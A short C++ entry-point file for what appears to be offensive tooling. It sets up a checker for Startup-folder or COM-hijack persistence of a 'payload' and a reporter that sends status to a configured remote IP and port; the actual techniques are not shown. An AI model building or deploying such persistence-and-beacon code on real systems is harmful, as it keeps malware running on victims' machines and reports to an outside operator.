#include "config.h"
#include "core/PersistenceMonitor.h"
#include "core/Reporter.h"
#include "techniques/ComPersistenceChecker.h"
#include "techniques/StartupPersistenceChecker.h"

#include <iostream>
#include <memory>
#include <string>

int wmain() {
    const std::wstring payload_path(kPayloadPath);

    std::unique_ptr<IPersistenceChecker> checker;
    if (kUseStartup) {
        checker = std::make_unique<StartupPersistenceChecker>(kStartupFolder, payload_path);
    } else {
        checker = std::make_unique<ComPersistenceChecker>(kComClsid);
    }

    auto reporter = std::make_unique<Reporter>(kRemoteIP, kRemotePort);
    PersistenceMonitor monitor(payload_path, std::move(checker), std::move(reporter));

    std::cout << "[*] Persistence monitor started (" << (kUseStartup ? "startup" : "com")
              << ") -> " << kRemoteIP << ":" << kRemotePort << "\n";

    monitor.Run();
    return 0;
}